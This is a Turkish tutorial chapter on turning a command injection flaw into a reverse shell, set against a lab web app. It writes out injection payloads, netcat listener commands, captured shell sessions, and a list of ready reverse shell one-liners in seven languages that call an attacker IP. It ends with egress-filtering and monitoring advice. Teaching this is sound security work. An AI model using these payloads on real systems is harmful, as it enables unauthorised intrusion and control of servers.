---
title: "Bölüm 5 - Command Injection ile Reverse Shell Almak"
ana-not: "[[00_Command_Injection_İndeks]]"
tarih: 2026-12-26
aliases:
  - Command Injection Reverse Shell
  - Reverse Shell Payload'ları
  - Netcat Dinleyici
tags:
  - siber-guvenlik
  - web
  - command-injection
  - reverse-shell
---

# Bölüm 5 - Command Injection ile Reverse Shell Almak

> 📚 [İndeks](00_Command_Injection_%C4%B0ndeks.md) · ⬅️ [Bölüm 4](04_Blind_Command_Injection.md)

> [!WARNING]
> **Yasal uyarı**
> Bu payload'ları yalnızca kendi lab ortamında veya izinli hedeflerde kullan.

Command Injection saldırıları, saldırganlara bir sistemde komut çalıştırma yetkisi sağladığından dolayı hedef sistemde Reverse Shell alınması mümkün olabilmektedir. Reverse Shell, hedef sistemde çalışan bir kabuk programının saldırganın kontrolündeki bir sunucuya bağlanmasıdır. Bu, saldırganın hedef sistemdeki işlemleri kontrol etmesini ve hatta tam kontrol sağlamasını sağlar.

## Reverse Shell Nasıl Çalışır?
Reverse Shell almak için, saldırgan, hedef sistemde bir shell (kabuk) açacak bir komut çalıştırmalıdır. Bu komut, hedef sistemde çalıştığı zaman saldırganın kontrol ettiği bir sunucuya bağlanmalıdır. Saldırgan, Reverse Shell almak için genellikle bir dinleyici sunucu kullanır ve hedef sistemdeki kabuk programının bu sunucuya bağlanmasını bekler.

Örnek bir Command Injection saldırısı ve Reverse Shell almak için kullanılan komut şu şekilde olabilir:

```bash
google.com ; nc -e /bin/sh 192.168.1.10 4444
```

Bu komutta `;`'dan önceki kısım uygulamanın kendi komutuna girdi olur, ardından `nc` komutu çalışarak bir Reverse Shell alınır. "`nc`" komutu, "`/bin/sh`" kabuğunu (bash kabuğu gibi) kullanarak saldırganın kontrol ettiği `192.168.1.10` IP adresindeki makinenin 4444 portuna bağlanır; bu portu saldırgan dinlemektedir.

## Reverse Shell Nasıl Alınır?
Öncelikle hedefin saldırgana bağlanabilmesi için saldırganın dinleyici bir sunucu oluşturması gerekmektedir. Bu işlem aşağıda verilen komut ile netcat (`nc`) aracını kullanılarak yapılmıştır. 4444 numaralı port dinlemeye alınmıştır.

**Netcat (nc):** Netcat, ağ bağlantıları üzerinden veri iletimi sağlayan bir araçtır. Hem TCP hem de UDP bağlantıları kurabilir, dosyaları aktarabilir ve port taraması gibi ağ görevlerini gerçekleştirebilir.

* `-l`: Bu parametre, netcat'i dinleme moduna (listening mode) geçirir. Yani, netcat belirli bir port üzerinden gelen bağlantıları dinler ve işler.
* `-v`: Bu parametre, netcat'in çalışırken detaylı çıktılar üretmesini sağlar. Bu şekilde, bağlantıların oluşturulması ve veri alışverişi hakkında daha fazla bilgi edinilebilir.
* `-p 4444`: Bu parametre, netcat'in belirli bir portu dinlemesini sağlar. Örneğin, "4444" portunu dinleyen bir netcat komutu, bu porttan gelen bağlantıları dinler.

```
┌─[root@workstation]─[~]
└──╼ # nc -lvp 4444
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Listening on :::4444
Ncat: Listening on 0.0.0.0:4444
```

Command Injection zafiyetine sahip web uygulamasında girdi bölümüne açılan dinleme noktasına bağlantı yapılmasını sağlayacak olan payload girilmiştir.

Bu komut, netcat (`nc`) aracılığıyla (`/bin/bash`) bir kabuk açmayı ve `172.20.1.145` IP adresi ve 4444 portuna bir reverse shell bağlantısı kurmayı amaçlar. Bu komutu daha detaylı açıklamak gerekirse:

* `;`: Komutları birbirinden ayırır. Önceki komut bittikten sonra, başarılı olup olmadığına bakılmaksızın sıradaki komut çalışır.
* `nc`: Netcat aracını temsil eder.
* `-e /bin/bash`: Bağlantı kurulduğunda, shell olarak `/bin/bash` kullanılmasını sağlar.
* `172.20.1.145`: Saldırganın dinleme yapan makinesinin IP adresidir.
* `4444`: Saldırganın dinlediği port numarasıdır.

```bash
; nc -e /bin/bash 172.20.1.145 4444
```

Payload hedef sisteme gönderildikten sonra dinleyici sunucuya bağlantının ulaşması beklenmektedir. Aşağıda verilen örnekte "`Ncat: Connection from 172.20.1.55.`" ifadesi ile bağlantının hedef sistem ile başarılı bir şekilde kurulduğu belirtilmektedir.

```
┌─[root@workstation]─[~]
└──╼ # nc -lvp 4444
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Listening on :::4444
Ncat: Listening on 0.0.0.0:4444
Ncat: Connection from 172.20.1.55.
Ncat: Connection from 172.20.1.55:37482.
ls
assets
index.php
whoami
www-data
hostname
squirrel
```

Bu aşamada istenilen shell komutları çalıştırılabilecektir. Örnek olarak `ls`, `whoami`, `hostname` gibi komutlar çalıştırılmıştır.

## Alternatif Reverse Shell Payload'ları
Yukarıdaki örnekte hedef sistemde netcat aracının çalıştırılması sağlanarak reverse shell alınmıştır. Aşağıdaki örnekte `bash` komutu ile reverse shell alınmıştır.

Öncelikle yine saldırgan sunucuda bir dinleme noktası netcat ile başlatılmıştır.

```bash
nc -lvp 4444
```

İkinci aşama olarak hedef uygulamada payload çalıştırılmıştır.

```bash
; bash -c 'bash -i >& /dev/tcp/172.20.1.145/4444 0>&1'
```

Bu komut, hedef sistemde bir kabuk oluşturarak, saldırganın `172.20.1.145` IP adresi ve 4444 portuna bağlantı kurmasını sağlar. Bu bağlantı, saldırganın hedef sistemde etkileşimli bir kabuk açmasını ve hedef sistemi kontrol etmesini sağlar.

* `bash -c`: Bu, Bash kabuğunun "`-c`" (command) parametresiyle birlikte bir komut çalıştırmasını sağlar.
* `'bash -i >& /dev/tcp/172.20.1.145/4444 0>&1'`: Bu komut, bir Bash kabuğu oluşturur. Detayları şu şekildedir:
    * `bash -i`: Interaktif bir Bash kabuğu oluşturur.
    * `>& /dev/tcp/172.20.1.145/4444`: Standart çıktıyı (stdout) ve standart hata çıktısını (stderr) belirtilen IP adresi (`172.20.1.145`) ve port numarasına yönlendirir. Bu, reverse shell bağlantısını başlatır.
    * `0>&1`: Standart girişi (stdin), standart çıktıya (stdout) yönlendirir. Bu, girişin de reverse shell üzerinden yönlendirilmesini sağlar.

Payload'ın başarılı bir şekilde çalışmasının ardından aşağıda belirtilen şekilde bağlantı kurulduğu görülecektir. İstenilen shell komutlarının çalıştırılması mümkün olabilecektir.

```
┌─[✗]─[root@workstation]─[~]
└──╼ # nc -lvp 4444
Ncat: Version 7.80 ( https://nmap.org/ncat )
Ncat: Listening on :::4444
Ncat: Listening on 0.0.0.0:4444
Ncat: Connection from 172.20.1.55.
Ncat: Connection from 172.20.1.55:47912.
www-data@squirrel:/var/www/html$ ls
ls
assets
index.php
www-data@squirrel:/var/www/html$ whoami
whoami
www-data
www-data@squirrel:/var/www/html$ hostname
hostname
squirrel
```

## Reverse Shell Payload'ları Üretmek
Bu tarz saldırılar için payload üretici araçlar kullanmak faydalı olabilmektedir. Örneğin: www.revshells.com

revshells web sitesi ile istenilen türde geniş bir yelpazede payload üretilebilmektedir. Aşağıda web sitesinin kullanımına ait bir örnek görsel verilmiştir:

## Çeşitli Diller için Reverse Shell Payload'ları
Bu payload'lar, çeşitli dillerde hedef sistemde bir reverse shell açmayı amaçlar. IP adresi ve port numarası, saldırganın dinleyici makinesinin IP adresi ve dinlenen port ile değiştirilmelidir.

### Bash
```bash
bash -i >& /dev/tcp/172.20.1.145/4444 0>&1
```

### Python
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("172.20.1.145",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

### Perl
```bash
perl -e 'use Socket;$i="172.20.1.145";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

### PHP
```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/172.20.1.145/4444 0>&1'"); ?>
```

### Ruby
```bash
ruby -rsocket -e'f=TCPSocket.open("172.20.1.145",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

### Powershell
```powershell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('172.20.1.145',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### Java
```java
Runtime.getRuntime().exec(new String[]{"bash","-c","exec 5<>/dev/tcp/172.20.1.145/4444;cat <&5 | while read line; do $line 2>&5 >&5; done"})
```

> [!TIP]
> **Ek not (kaynak metne ait değil)**
> - **`nc -e` her yerde çalışmaz:** Ubuntu gibi dağıtımlarda varsayılan gelen OpenBSD netcat sürümünde `-e` seçeneği yoktur. Bağlantı gelmezse sebebi bu olabilir.
> - **`/dev/tcp` gerçek bir dosya değildir:** Bash'in kendi özelliğidir, `sh` içinde çalışmaz. Payload'ın `bash -c '...'` içine alınmasının sebebi budur.
> - **Savunma tarafı:** Sunucudan dışarı giden bağlantıları kısıtlamak (egress filtreleme) reverse shell'i büyük ölçüde engeller. Web sunucusu kullanıcısının (`www-data`) `bash`, `sh` veya `nc` başlatması ve dışarı bağlantı açması izlenmesi gereken bir belirtidir.

---
> 📚 [İndeks](00_Command_Injection_%C4%B0ndeks.md) · ⬅️ [Bölüm 4](04_Blind_Command_Injection.md) · ➡️ [Bölüm 6](06_Command_Injection_Filtre_Atlatma.md)
